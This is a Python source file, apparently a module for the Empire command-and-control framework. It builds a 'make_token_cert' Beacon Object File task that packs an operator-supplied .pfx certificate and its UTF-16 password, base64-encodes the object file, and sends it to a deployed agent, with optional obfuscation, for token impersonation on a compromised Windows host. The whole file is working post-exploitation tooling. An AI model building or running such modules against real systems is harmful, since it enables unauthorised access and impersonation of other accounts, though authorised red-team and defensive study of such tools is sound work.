import base64
from pathlib import Path

from empire.server.core.module_context import ModuleContext
from empire.server.core.module_models import ModuleResult
from empire.server.utils.bof_packer import Packer


class Module:
    """make_token_cert reads the .pfx bytes from the operator's filesystem and
    ships them as (bytes cert, bytes password) — see entry.c."""

    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        arch = context.params.get("Architecture", "x64")
        bof_ref = (
            context.module.bof.x64 if arch == "x64" else context.module.bof.x86
        )
        bof_data = context.read_source_bytes(bof_ref)
        b64_bof_data = base64.b64encode(bof_data).decode("utf-8")

        packer = Packer()
        pfx_path = context.params.get("PfxPath", "") or ""
        pfx_bytes = Path(pfx_path).read_bytes() if pfx_path else b""
        packer.addbytes(pfx_bytes)

        password = context.params.get("PfxPassword", "") or ""
        if isinstance(password, str):
            password = password.encode("utf-16le")
        packer.addbytes(password)

        output = context.main_menu.modulesv2.format_bof_output(
            bof_data_b64=b64_bof_data,
            hex_data=packer.getbuffer_data(),
            agent_language=context.agent_language,
            obfuscate=context.obfuscate,
        )
        if isinstance(output, ModuleResult):
            return output
        return ModuleResult(data=output)
